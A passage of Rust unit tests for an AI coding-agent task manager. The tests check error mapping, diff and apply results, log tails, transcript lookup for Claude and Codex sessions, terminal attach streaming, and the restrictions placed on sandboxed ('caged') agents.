        // can emit from its SOURCE and assert each maps to a DOMAIN
        // class (anything but Internal); a typo on either side would
        // otherwise degrade silently to Internal and break scripted
        // callers months later.
        let ts = std::fs::read_to_string(
            std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../src/lib/cliRpc.ts"),
        )
        .expect("cliRpc.ts readable from the workspace");
        let mut codes = Vec::new();
        let mut rest = ts.as_str();
        while let Some(at) = rest.find("sendErr(") {
            rest = &rest[at + "sendErr(".len()..];
            // Only CALL sites count: the first argument must be a string
            // literal (possibly on the next line). The function's own
            // definition (`sendErr(code: string, ...)`) is skipped.
            let arg = rest.trim_start();
            let Some(lit) = arg.strip_prefix('"') else { continue };
            let Some(q2) = lit.find('"') else { break };
            codes.push(lit[..q2].to_string());
        }
        codes.sort();
        codes.dedup();
        assert!(
            codes.len() >= 4,
            "expected the webview's sentinel codes, found {codes:?} (did sendErr move?)"
        );
        for code in &codes {
            let (mapped, msg) = parse_send_error(&format!("cli_send:{code}: human text"));
            assert_ne!(
                mapped,
                ErrorCode::Internal,
                "webview code {code:?} does not map to a domain class"
            );
            assert_eq!(msg, "human text");
        }
    }

    #[test]
    fn send_wait_detects_a_vanished_queue() {
        // Queued, then the webview reloads: the queue empties with no
        // delivery report and the agent sits idle. That is exit 9, not
        // a false "done" and not a hang.
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "queued", "capable": true })),
        );
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let reply = handle(&req(send_cmd("solo", true), Some("tok")), &host);
        let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
        let wait = s.wait.expect("wait result");
        assert_eq!(wait.outcome, WaitOutcome::NotDelivered);
        assert!(
            wait.detail.as_deref().unwrap_or("").contains("queue"),
            "{wait:?}"
        );
    }

    // ── apply / diff ─────────────────────────────────────────────────

    #[test]
    fn apply_reports_counts_on_success() {
        let host = StubHost::default();
        *host.apply_result.lock().unwrap() =
            Some(Ok(crate::SendDiffResult { tracked_files: 3, untracked_files: 1 }));
        let reply = handle(
            &req(Command::Apply { task: "solo".into(), project: None }, Some("tok")),
            &host,
        );
        let Some(ReplyData::Apply(a)) = reply.data else { panic!("expected apply, got {reply:?}") };
        assert_eq!(a.task_id, "w3");
        assert_eq!(a.tracked_files, 3);
        assert_eq!(a.untracked_files, 1);
    }

    #[test]
    fn apply_failure_modes_have_pinned_classes() {
        // The three documented failure modes each map to their class:
        // main-checkout (unsupported), dirty main (precondition), and
        // a --3way conflict (its own exit-10 code, saying markers are
        // in main NOW).
        let cases: Vec<(crate::SendDiffError, ErrorCode, &str)> = vec![
            (crate::SendDiffError::MainCheckout, ErrorCode::Unsupported, "main checkout"),
            (crate::SendDiffError::DirtyMain, ErrorCode::BadRequest, "uncommitted"),
            (
                crate::SendDiffError::Conflict {
                    main: "/repo/web".into(),
                    detail: "Applied patch to 'x' with conflicts.".into(),
                },
                ErrorCode::ApplyConflict,
                "CONFLICTED",
            ),
        ];
        for (scripted, code, needle) in cases {
            let host = StubHost::default();
            *host.apply_result.lock().unwrap() = Some(Err(scripted));
            let reply = handle(
                &req(Command::Apply { task: "solo".into(), project: None }, Some("tok")),
                &host,
            );
            let err = reply.error.expect("error");
            assert_eq!(err.code, code);
            assert!(err.message.contains(needle), "{}", err.message);
        }
    }

    #[test]
    fn diff_summarizes_and_gates_the_full_patch() {
        let summary = || crate::TaskDiffSummary {
            commits: "abc123 fix\n".into(),
            diff: "--- a/x\n+++ b/x\n".into(),
            files_changed: 2,
            insertions: 10,
            deletions: 3,
            untracked: 1,
        };
        let host = StubHost::default();
        *host.diff_result.lock().unwrap() = Some(Ok(summary()));
        let reply = handle(
            &req(
                Command::Diff { task: Some("solo".into()), project: None, full: false, cwd: None },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Diff(d)) = reply.data else { panic!("expected diff, got {reply:?}") };
        assert_eq!((d.files_changed, d.insertions, d.deletions, d.untracked), (2, 10, 3, 1));
        assert!(d.diff.is_none(), "summary must not carry the patch");
        *host.diff_result.lock().unwrap() = Some(Ok(summary()));
        let reply = handle(
            &req(
                Command::Diff { task: Some("solo".into()), project: None, full: true, cwd: None },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Diff(d)) = reply.data else { panic!("expected diff, got {reply:?}") };
        assert!(d.diff.as_deref().unwrap_or("").contains("+++"), "{d:?}");
    }

    // ── logs ─────────────────────────────────────────────────────────

    #[test]
    fn logs_reads_the_ring_tail() {
        let host = StubHost::default();
        host.role_ptys
            .lock()
            .unwrap()
            .insert(("w3".into(), "agent".into()), "pty1".into());
        host.pty_rings
            .lock()
            .unwrap()
            .insert("pty1".into(), (b"0123456789".to_vec(), false));
        let logs = |last_bytes| {
            handle(
                &req(
                    Command::Logs {
                        task: Some("solo".into()),
                        project: None,
                        shell: false,
                        tab: None,
                        last_bytes,
                        cwd: None,
                    },
                    Some("tok"),
                ),
                &host,
            )
        };
        let Some(ReplyData::Logs(l)) = logs(None).data else { panic!("expected logs") };
        assert_eq!(l.data, "0123456789");
        assert_eq!(l.source, "agent");
        assert!(!l.truncated);
        let Some(ReplyData::Logs(l)) = logs(Some(4)).data else { panic!("expected logs") };
        assert_eq!(l.data, "6789");
        assert!(l.truncated, "a capped tail must say older output was dropped");
        // No aux terminal registered: --shell is a clean unsupported.
        let reply = handle(
            &req(
                Command::Logs {
                    task: Some("solo".into()),
                    project: None,
                    shell: true,
                    tab: None,
                    last_bytes: None,
                    cwd: None,
                },
                Some("tok"),
            ),
            &host,
        );
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("aux"), "{}", err.message);
    }

    // ── result ───────────────────────────────────────────────────────

    #[test]
    fn claude_project_dir_name_matches_the_live_layout() {
        assert_eq!(
            claude_project_dir_name("/Users/x/dev/external/termic"),
            "-Users-x-dev-external-termic"
        );
        // '.' becomes '-' too (observed: /Users/x/.config/dotfiles).
        assert_eq!(
            claude_project_dir_name("/Users/x/.config/dotfiles"),
            "-Users-x--config-dotfiles"
        );
        assert_eq!(claude_project_dir_name("/a_b c.d"), "-a-b-c-d");
    }

    #[test]
    fn last_assistant_text_reads_the_final_message() {
        use termic_remote::transcript::last_assistant_text;
        let jsonl = concat!(
            r#"{"type":"user","message":{"content":"do it"}}"#, "\n",
            r#"{"type":"assistant","message":{"content":[{"type":"text","text":"working on it"}]}}"#, "\n",
            r#"{"type":"assistant","message":{"content":[{"type":"tool_use","name":"Bash"}]}}"#, "\n",
            r#"{"type":"assistant","message":{"content":[{"type":"text","text":"All tests pass."}]}}"#, "\n",
            r#"{"type":"summary","summary":"irrelevant"}"#, "\n",
        );
        assert_eq!(last_assistant_text(jsonl).as_deref(), Some("All tests pass."));
        // Tool-use-only tail lines are skipped, not returned empty.
        let jsonl = concat!(
            r#"{"type":"assistant","message":{"content":[{"type":"text","text":"the answer"}]}}"#, "\n",
            r#"{"type":"assistant","message":{"content":[{"type":"tool_use","name":"Bash"}]}}"#, "\n",
        );
        assert_eq!(last_assistant_text(jsonl).as_deref(), Some("the answer"));
        assert_eq!(last_assistant_text(r#"{"type":"user"}"#), None);
        assert_eq!(last_assistant_text("not json at all"), None);
    }

    #[test]
    fn result_reads_the_transcript_for_the_task_cwd() {
        let home = tempfile::tempdir().unwrap();
        let mut host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        // Pin the transcript via the persisted default tab's session id.
        host.tasks[2].persisted_tabs = vec![crate::PersistedTab {
            agent_args: Vec::new(),
            id: "tab1".into(),
            cli: "claude".into(),
            is_default: true,
            session_id: Some("sess42".into()),
            ..Default::default()
        }];
        let dir = home
            .path()
            .join(".claude/projects")
            .join(claude_project_dir_name("/tasks/web/solo"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("sess42.jsonl"),
            r#"{"type":"assistant","message":{"content":[{"type":"text","text":"done, see RESULT.md"}]}}"#,
        )
        .unwrap();
        let reply = handle(
            &req(
                Command::LastResult { task: Some("solo".into()), project: None, cwd: None },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::LastResult(r)) = reply.data else {
            panic!("expected result, got {reply:?}")
        };
        assert_eq!(r.text, "done, see RESULT.md");
        assert!(r.transcript.ends_with("sess42.jsonl"));
        assert_eq!(r.agent, "claude");
    }

    #[test]
    fn a_shared_checkout_finds_its_session_on_any_tab() {
        // The default tab has no id, the right split's does: that one is the
        // chat, where picking the default tab first refused it.
        let home = tempfile::tempdir().unwrap();
        let mut host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        host.tasks[2].is_main_checkout = true;
        host.tasks[2].persisted_tabs = vec![crate::PersistedTab { id: "a".into(), cli: "claude".into(), is_default: true, ..Default::default() }];
        host.tasks[2].right_split_tabs = vec![crate::PersistedTab { id: "b".into(), cli: "claude".into(), session_id: Some("s7".into()), ..Default::default() }];
        let dir = home.path().join(".claude/projects").join(claude_project_dir_name("/tasks/web/solo"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("s7.jsonl"), "").unwrap();
        std::fs::write(dir.join("someone-else.jsonl"), "").unwrap();
        let t = host.tasks[2].clone();
        let (file, _) = claude_transcript_file(&host, &t).unwrap();
        assert!(file.ends_with("s7.jsonl"), "{file:?}");
        // and with no id anywhere it still refuses rather than guess
        host.tasks[2].right_split_tabs.clear();
        let t = host.tasks[2].clone();
        assert!(claude_transcript_file(&host, &t).is_err());
    }

    #[test]
    fn result_refuses_non_claude_agents_and_missing_transcripts() {
        let home = tempfile::tempdir().unwrap();
        let mut host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        host.tasks[2].cli = "codex".into();
        let cmd = || Command::LastResult { task: Some("solo".into()), project: None, cwd: None };
        let err = handle(&req(cmd(), Some("tok")), &host).error.expect("error");
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("RESULT.md"), "{}", err.message);
        // Claude agent, but no transcript on disk yet.
        let host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        let err = handle(&req(cmd(), Some("tok")), &host).error.expect("error");
        assert_eq!(err.code, ErrorCode::NotFound);
    }

    /// An agent whose Settings env sets `CLAUDE_CONFIG_DIR` (here a clone)
    /// writes its transcripts there, not under `~/.claude`. Reading only the
    /// default dir showed a phone an empty chat for every such task.
    #[test]
    fn a_relocated_claude_config_dir_is_where_the_chat_is_read() {
        let home = tempfile::tempdir().unwrap();
        let cfg = home.path().join("alt-claude");
        let mut host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        host.tasks[2].cli = "claude-work".into();
        host.agent_dirs.insert("claude-work".into(), ("claude".into(), Some(cfg.clone())));
        let line = |text: &str| format!(r#"{{"type":"assistant","message":{{"content":[{{"type":"text","text":"{text}"}}]}}}}"#);
        let relocated = cfg.join("projects").join(claude_project_dir_name("/tasks/web/solo"));
        std::fs::create_dir_all(&relocated).unwrap();
        std::fs::write(relocated.join("s1.jsonl"), line("from the relocated dir")).unwrap();
        let (_, turns) = transcript_turns(&host, "solo", None).unwrap();
        assert_eq!(turns.iter().map(|t| t.text.as_str()).collect::<Vec<_>>(), ["from the relocated dir"]);
        // Nothing there yet: an older session under the default dir still shows.
        std::fs::remove_file(relocated.join("s1.jsonl")).unwrap();
        let fallback = home.path().join(".claude/projects").join(claude_project_dir_name("/tasks/web/solo"));
        std::fs::create_dir_all(&fallback).unwrap();
        std::fs::write(fallback.join("s0.jsonl"), line("from the default dir")).unwrap();
        let (_, turns) = transcript_turns(&host, "solo", None).unwrap();
        assert_eq!(turns.iter().map(|t| t.text.as_str()).collect::<Vec<_>>(), ["from the default dir"]);
    }

    /// Two claude tabs in one task: the phone's chat tab picks which
    /// session is read, and the main one stays what no tab asks for.
    #[test]
    fn a_tab_reads_its_own_session_and_none_reads_the_main_one() {
        let home = tempfile::tempdir().unwrap();
        let mut host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        let tab = |id: &str, sid: &str, main: bool| crate::PersistedTab { id: id.into(), cli: "claude".into(), session_id: Some(sid.into()), is_default: main, ..Default::default() };
        host.tasks[2].cli = "claude".into();
        host.tasks[2].persisted_tabs = vec![tab("main", "s-main", true), tab("second", "s-second", false)];
        let line = |text: &str| format!(r#"{{"type":"assistant","message":{{"content":[{{"type":"text","text":"{text}"}}]}}}}"#);
        let dir = home.path().join(".claude/projects").join(claude_project_dir_name("/tasks/web/solo"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("s-main.jsonl"), line("main chat")).unwrap();
        std::fs::write(dir.join("s-second.jsonl"), line("second chat")).unwrap();
        let text = |tab: Option<&str>| transcript_turns(&host, "solo", tab).unwrap().1.into_iter().map(|t| t.text).collect::<Vec<_>>();
        assert_eq!(text(None), ["main chat"]);
        assert_eq!(text(Some("second")), ["second chat"]);
        assert_eq!(text(Some("main")), ["main chat"]);
        assert!(transcript_turns(&host, "solo", Some("gone")).is_err());
    }

    /// A clone that sets no env of its own runs with its parent's
    /// `CLAUDE_CONFIG_DIR`, so that is where its chat is; one with its own
    /// keeps it; plain claude with none keeps the default dir.
    #[test]
    fn a_clone_reads_the_config_dir_it_inherits() {
        let agent = |id: &str, extends: Option<&str>, env: &[(&str, &str)]| {
            let mut a = crate::default_agents().into_iter().next().unwrap();
            a.id = id.into();
            a.extends = extends.map(Into::into);
            a.env = env.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect();
            a
        };
        let home = Path::new("/Users/u");
        let agents = vec![
            agent("claude", None, &[("CLAUDE_CONFIG_DIR", "~/.alt-claude")]),
            agent("c2", Some("claude"), &[]),
            agent("c3", Some("claude"), &[("CLAUDE_CONFIG_DIR", "/Users/u/.c3")]),
        ];
        let got = |id: &str| agent_base_and_dir_in(agents.clone(), id, home);
        assert_eq!(got("c2"), ("claude".into(), Some(PathBuf::from("/Users/u/.alt-claude"))));
        assert_eq!(got("c3"), ("claude".into(), Some(PathBuf::from("/Users/u/.c3"))));
        let plain = vec![agent("claude", None, &[])];
        assert_eq!(agent_base_and_dir_in(plain, "claude", home), ("claude".into(), Some(PathBuf::from("/Users/u/.claude"))));
    }

    /// A clone task on the shared checkout whose session id was recorded on
    /// a plain `claude` tab still finds it, rather than reading as shared.
    #[test]
    fn a_clone_task_finds_the_session_pinned_on_a_claude_tab() {
        let home = tempfile::tempdir().unwrap();
        let mut host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        host.tasks[2].cli = "claude-work".into();
        host.tasks[2].is_main_checkout = true;
        host.agent_dirs.insert("claude-work".into(), ("claude".into(), None));
        host.tasks[2].persisted_tabs = vec![crate::PersistedTab {
            id: "tab1".into(),
            cli: "claude".into(),
            is_default: true,
            session_id: Some("sess7".into()),
            ..Default::default()
        }];
        let dir = home.path().join(".claude/projects").join(claude_project_dir_name("/tasks/web/solo"));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("sess7.jsonl"), r#"{"type":"assistant","message":{"content":[{"type":"text","text":"pinned"}]}}"#).unwrap();
        let (_, turns) = transcript_turns(&host, "solo", None).unwrap();
        assert_eq!(turns.iter().map(|t| t.text.as_str()).collect::<Vec<_>>(), ["pinned"]);
    }

    /// A remote client's chat for a Codex task: the rollout named by the
    /// session id its tab recorded, read into turns. A shared checkout
    /// without that id is refused rather than guessed at.
    #[test]
    fn a_codex_tasks_transcript_is_its_recorded_session() {
        let home = tempfile::tempdir().unwrap();
        let mut host = StubHost { home: Some(home.path().to_path_buf()), ..Default::default() };
        host.tasks[2].cli = "codex".into();
        host.tasks[2].persisted_tabs = vec![crate::PersistedTab {
            id: "tab1".into(),
            cli: "codex".into(),
            is_default: true,
            session_id: Some("019a0000-0000-7000-8000-000000000001".into()),
            ..Default::default()
        }];
        let day = home.path().join(".codex/sessions/2026/01/02");
        std::fs::create_dir_all(&day).unwrap();
        std::fs::write(
            day.join("rollout-2026-01-02T09-00-00-019a0000-0000-7000-8000-000000000001.jsonl"),
            concat!(
                r#"{"type":"session_meta","payload":{"cwd":"/tasks/web/solo"}}"#, "\n",
                r#"{"type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"fix it"}]}}"#, "\n",
                r#"{"type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"fixed"}]}}"#,
            ),
        )
        .unwrap();
        let (id, turns) = transcript_turns(&host, "solo", None).unwrap();
        assert_eq!(id, host.tasks[2].id);
        assert_eq!(turns.iter().map(|t| t.text.as_str()).collect::<Vec<_>>(), ["fix it", "fixed"]);
        // The same task on the shared checkout, with no recorded id.
        host.tasks[2].persisted_tabs.clear();
        host.tasks[2].is_main_checkout = true;
        let err = transcript_turns(&host, "solo", None).unwrap_err();
        assert_eq!(err, SHARED_CHECKOUT_CHAT);
        // A claude task there gets the same words for a person, not the
        // CLI's advice to an agent (write RESULT.md).
        host.tasks[2].cli = "claude".into();
        let err = transcript_turns(&host, "solo", None).unwrap_err();
        assert_eq!(err, SHARED_CHECKOUT_CHAT);
        assert!(!err.contains("RESULT.md"));
    }

    // ── attach ───────────────────────────────────────────────────────

    #[test]
    fn attach_without_a_transport_is_refused_in_dispatch() {
        let host = StubHost::default();
        let reply = handle(
            &req(
                Command::Attach { task: Some("solo".into()), project: None, shell: false, tab: None, cwd: None },
                Some("tok"),
            ),
            &host,
        );
        assert_eq!(reply.error.expect("error").code, ErrorCode::BadRequest);
    }

    fn attach_host() -> StubHost {
        let host = StubHost::default();
        host.role_ptys
            .lock()
            .unwrap()
            .insert(("w3".into(), "agent".into()), "pty1".into());
        host.pty_rings
            .lock()
            .unwrap()
            .insert("pty1".into(), (b"SCREEN".to_vec(), false));
        host
    }

    fn attach_req(task: &str) -> Request {
        req(
            Command::Attach { task: Some(task.into()), project: None, shell: false, tab: None, cwd: None },
            Some("tok"),
        )
    }

    /// Read attach lines until a predicate matches, with a deadline.
    fn read_until<R: std::io::BufRead>(
        reader: &mut R,
        mut pred: impl FnMut(&proto::AttachLine) -> bool,
    ) -> proto::AttachLine {
        loop {
            let line = proto::read_line(reader).unwrap().expect("line before EOF");
            let parsed = proto::parse_attach_line(&line).unwrap();
            if pred(&parsed) {
                return parsed;
            }
        }
    }

    #[test]
    fn attach_session_streams_both_ways_and_detaches_cleanly() {
        let (sock, _guard, host) = spawn_server_arc(attach_host());
        let mut stream = proto::local::connect(&sock).unwrap();
        stream.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        proto::write_msg(&mut stream, &attach_req("solo")).unwrap();
        let mut reader = BufReader::new(stream.try_clone().unwrap());
        // ready, then the backlog replay.
        let ready = read_until(&mut reader, |l| matches!(l, proto::AttachLine::Frame(_)));
        let proto::AttachLine::Frame(f) = &ready else { unreachable!() };
        assert_eq!(f.kind, "ready");
        let backlog = read_until(&mut reader, |l| {
            matches!(l, proto::AttachLine::Frame(f) if f.kind == "out")
        });
        let proto::AttachLine::Frame(f) = &backlog else { unreachable!() };
        assert_eq!(f.data_bytes().unwrap(), b"SCREEN");
        // Keystrokes + resize flow into the PTY.
        proto::write_msg(&mut stream, &proto::AttachFrame::input(b"ls\r")).unwrap();
        proto::write_msg(&mut stream, &proto::AttachFrame::resize(50, 180)).unwrap();
        let deadline = Instant::now() + Duration::from_secs(5);
        while host.pty_inputs.lock().unwrap().is_empty() || host.resizes.lock().unwrap().is_empty()
        {
            assert!(Instant::now() < deadline, "input/resize never reached the host");
            std::thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(host.pty_inputs.lock().unwrap()[0], ("pty1".to_string(), b"ls\r".to_vec()));
        assert_eq!(host.resizes.lock().unwrap()[0], ("pty1".to_string(), 50, 180));
        // Live output reaches the client.
        host.taps.lock().unwrap().get("pty1").unwrap()[0]
            .send(crate::PtyTapMsg::Data(b"output!".to_vec()))
            .unwrap();
        let out = read_until(&mut reader, |l| {
            matches!(l, proto::AttachLine::Frame(f) if f.kind == "out")
        });
        let proto::AttachLine::Frame(f) = &out else { unreachable!() };
        assert_eq!(f.data_bytes().unwrap(), b"output!");
        // Clean detach ends the session with the final Reply.
        proto::write_msg(&mut stream, &proto::AttachFrame::detach("detached")).unwrap();
        let done = read_until(&mut reader, |l| matches!(l, proto::AttachLine::Done(_)));
        let proto::AttachLine::Done(reply) = done else { unreachable!() };
        let Some(ReplyData::Attach(a)) = reply.data else { panic!("expected attach data") };
        assert_eq!(a.reason, "detached");
    }

    #[test]
    fn attach_session_ends_with_reason_when_the_server_side_closes() {
        // The server side ends sessions IN-BAND: archive posts its
        // reason, and the PTY reader posts "exited" at EOF (channel
        // disconnect alone cannot signal it: the session's own input
        // thread holds a sender clone).
        for reason in ["archived", "exited"] {
            let (sock, _guard, host) = spawn_server_arc(attach_host());
            let mut stream = proto::local::connect(&sock).unwrap();
            stream.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
            proto::write_msg(&mut stream, &attach_req("solo")).unwrap();
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            read_until(&mut reader, |l| {
                matches!(l, proto::AttachLine::Frame(f) if f.kind == "ready")
            });
            // Wait for the tap to register, then end it server-side.
            let deadline = Instant::now() + Duration::from_secs(5);
            while host.taps.lock().unwrap().get("pty1").is_none_or(|t| t.is_empty()) {
                assert!(Instant::now() < deadline, "tap never registered");
                std::thread::sleep(Duration::from_millis(5));
            }
            let expected = reason;
            host.taps.lock().unwrap().get("pty1").unwrap()[0]
                .send(crate::PtyTapMsg::Detach(reason.into()))
                .unwrap();
            // The in-band detach frame precedes the final Reply.
            let detach = read_until(&mut reader, |l| {
                matches!(l, proto::AttachLine::Frame(f) if f.kind == "detach")
            });
            let proto::AttachLine::Frame(f) = &detach else { unreachable!() };
            assert_eq!(f.reason.as_deref(), Some(expected));
            let done = read_until(&mut reader, |l| matches!(l, proto::AttachLine::Done(_)));
            let proto::AttachLine::Done(reply) = done else { unreachable!() };
            let Some(ReplyData::Attach(a)) = reply.data else { panic!("expected attach data") };
            assert_eq!(a.reason, expected);
        }
    }

    #[test]
    fn attach_refusal_keeps_the_connection_usable() {
        // No agent PTY registered: the attach errors as a normal Reply
        // and the SAME connection still serves requests.
        let (sock, _guard) = spawn_server(StubHost::default());
        let mut stream = proto::local::connect(&sock).unwrap();
        stream.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        proto::write_msg(&mut stream, &attach_req("solo")).unwrap();
        let mut reader = BufReader::new(stream.try_clone().unwrap());
        let reply: Reply = proto::read_msg(&mut reader).unwrap().unwrap();
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("no agent"), "{}", err.message);
        proto::write_msg(&mut stream, &req(Command::Hello, None)).unwrap();
        let reply: Reply = proto::read_msg(&mut reader).unwrap().unwrap();
        assert!(reply.ok);
    }
}

#[cfg(all(test, unix))]
mod codex_on_box_tests {
    use super::CODEX_ROLLOUT_SH;

    fn run(home: &std::path::Path, cwd: &str, sid: &str) -> String {
        let out = std::process::Command::new("/bin/sh").args(["-c", CODEX_ROLLOUT_SH, "sh", cwd, sid]).env("HOME", home).output().unwrap();
        String::from_utf8(out.stdout).unwrap()
    }

    #[test]
    fn finds_the_rollout_by_session_or_else_the_newest_for_the_folder() {
        let home = std::env::temp_dir().join(format!("codex-box-{}", std::process::id()));
        let day = home.join(".codex/sessions/2026/11/22");
        std::fs::create_dir_all(&day).unwrap();
        let meta = |cwd: &str| format!("{{\"type\":\"session_meta\",\"payload\":{{\"cwd\":\"{cwd}\"}}}}\nbody-for-{cwd}\n");
        std::fs::write(day.join("rollout-2026-11-22T10-00-00-aaa.jsonl"), meta("/w/task")).unwrap();
        std::fs::write(day.join("rollout-2026-11-22T11-00-00-bbb.jsonl"), meta("/w/other")).unwrap();
        assert!(run(&home, "/w/task", "").contains("body-for-/w/task"), "newest for the folder, skipping another folder's newer one");
        assert!(run(&home, "/w/none", "bbb").contains("body-for-/w/other"), "the named session wins");
        assert_eq!(run(&home, "/w/none", ""), "", "nothing for a folder with no session");
        let _ = std::fs::remove_dir_all(&home);
    }
}

#[cfg(test)]
mod chat_supported_tests {
    #[test]
    fn chat_is_for_the_agents_whose_logs_are_read_and_where_they_can_be() {
        use super::chat_supported;
        assert!(chat_supported("claude", false) && chat_supported("claude", true));
        assert!(chat_supported("codex", true));
        assert!(chat_supported("agy", false) && chat_supported("agy", true), "its SQLite file is fetched from a box");
        for local in ["copilot", "grok", "pi", "omp", "opencode", "muse", "cursor", "devin"] {
            assert!(chat_supported(local, false) && !chat_supported(local, true), "{local}: read on this computer only");
        }
        for other in ["my-custom", "shell"] {
            assert!(!chat_supported(other, false), "{other}");
        }
    }
}

#[cfg(test)]
mod caged_tests {
    //! A caged agent on its own per-spawn socket (spec/caged-task-spawn):
    //! the dispatch, the forced create and the listener's lifecycle.
    use super::test_support::*;
    use super::*;
    use crate::cli_policy::{Approval, CagedSpawn, SetupCage, TrustBoundary};
    use crate::profiles::ProfileId;
    use crate::{CreatedBy, SandboxMode};

    /// `c1` in web, caged in Enforce with a role; `ops` lives in another
    /// profile. Allow, whole profile, unless a test narrows it.
    fn host() -> StubHost {
        let mut h = StubHost::default();
        h.projects.push(Project { profile: ProfileId::Slug("work".into()), ..project("p9", "ops", "/repo/ops") });
        h.tasks.push(Task {
            sandbox_mode: Some(SandboxMode::Enforce),
            sandbox_enabled: true,
            sandbox_block_keychain: true,
            role: Some("gh-push".into()),
            ..task("c1", "caller", "p1", "/tasks/web/caller")
        });
        h.caged = CagedSpawn { boundary: TrustBoundary::WholeProfile, approval: Approval::Allow, ..Default::default() };
        h.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "ignored", "spawned": true })));
        h
    }

    fn caged(cmd: Command, h: &StubHost) -> Reply {
        handle_caged(&req(cmd, None), "c1", h, &mut VecSink::default())
    }

    fn new_cmd(name: &str) -> Command {
        serde_json::from_value(serde_json::json!({ "cmd": "new", "name": name })).unwrap()
    }

    fn with(name: &str, f: impl FnOnce(&mut Command)) -> Command {
        let mut c = new_cmd(name);
        f(&mut c);
        c
    }

    fn err(r: &Reply) -> (ErrorCode, String) {
        let e = r.error.as_ref().unwrap_or_else(|| panic!("expected a refusal, got {r:?}"));
        (e.code, e.message.clone())
    }

    fn new_task_calls(h: &StubHost) -> Vec<serde_json::Value> {
        h.rpc_calls.lock().unwrap().iter().filter(|(m, _)| m == "new_task").map(|(_, p)| p.clone()).collect()
    }

    #[test]
    fn a_caged_caller_reaches_only_its_allowlist_and_needs_no_token() {
        let h = host();
        assert!(caged(Command::Hello, &h).ok);
        h.script_rpc("list_agents", Ok(serde_json::json!({ "agents": [] })));
        assert!(caged(Command::Agents, &h).ok, "agents needs no token here");
        for raw in [
            r#"{"cmd":"list"}"#,
            r#"{"cmd":"attach","task":"w1"}"#,
            r#"{"cmd":"tab","task":"w1","kind":{"tab":"shell"}}"#,
            r#"{"cmd":"diff","task":"w1"}"#,
            r#"{"cmd":"open"}"#,
            r#"{"cmd":"quit","commit":true}"#,
        ] {
            let (code, msg) = err(&caged(serde_json::from_str(raw).unwrap(), &h));
            assert_eq!(code, ErrorCode::Unsupported, "{raw}");
            assert!(msg.contains("not available to a sandboxed agent"), "{raw}: {msg}");
        }
        assert_eq!(*h.quit_calls.lock().unwrap(), 0);
        // the Settings toggle still closes it, and an archived caller has none.
        let off = StubHost { enabled: false, ..host() };
        assert_eq!(err(&caged(Command::Agents, &off)).0, ErrorCode::CliDisabled);
        let mut gone = host();
        gone.tasks.last_mut().unwrap().archived = true;
        assert!(err(&caged(Command::Agents, &gone)).1.contains("no longer exists"));
    }

    #[test]
    fn forced_fields_win_over_the_request() {
        if !crate::sandbox::available() { return; }
        let h = host();
        let cmd = with("kid", |c| {
            if let Command::New { parent_task, cwd, sandbox, .. } = c {
                *parent_task = Some("w3".into());
                *cwd = Some("/repo/api".into());
                *sandbox = Some("enforce".into());
            }
        });
        let reply = caged(cmd, &h);
        assert!(reply.ok, "{reply:?}");
        let calls = new_task_calls(&h);
        let p = &calls[0];
        assert_eq!(p["projectId"], "p1", "the caller's own project, never the cwd's");
        assert_eq!(p["mode"], "worktree", "an omitted mode never falls back to the GUI's");
        assert_eq!(p["sandbox"], "enforce");
        assert_eq!(p["parentTaskId"], "c1", "the parent is the caller, whatever it claimed");
        assert_eq!(p["role"], "gh-push");
        assert_eq!(p["blockKeychain"], true);
        assert_eq!(p["createdBy"], serde_json::json!({ "task_id": "c1", "floor": "enforce" }));
        let nid = p["newTaskId"].as_str().unwrap().to_string();
        assert!(caged_pending(Some(&nid)).is_none(), "the pending entry lives only as long as the create");

        // the stored child is the forced one, and the caller's window hears of it.
        let (_, tasks) = h.projects_tasks();
        let kid = tasks.iter().find(|t| t.id == nid).unwrap();
        assert_eq!(kid.created_by, Some(CreatedBy { task_id: "c1".into(), floor: Some(SandboxMode::Enforce) }));
        let emitted = h.emitted.lock().unwrap();
        assert_eq!(emitted.len(), 1);
        let (label, event, payload) = &emitted[0];
        assert_eq!((label.as_str(), event.as_str()), ("main", CAGED_CREATED_EVENT));
        assert_eq!(
            payload,
            &serde_json::json!({ "parentTaskId": "c1", "childTaskId": nid, "childName": "kid", "projectName": "web" })
        );

        // a looser cage is refused, not tightened.
        let loose = with("kid2", |c| if let Command::New { sandbox, .. } = c { *sandbox = Some("off".into()) });
        assert!(err(&caged(loose, &h)).1.contains("looser"));
    }

    #[test]
    fn a_create_that_stored_something_else_is_stopped() {
        if !crate::sandbox::available() { return; }
        let h = StubHost { drop_forced: true, ..host() };
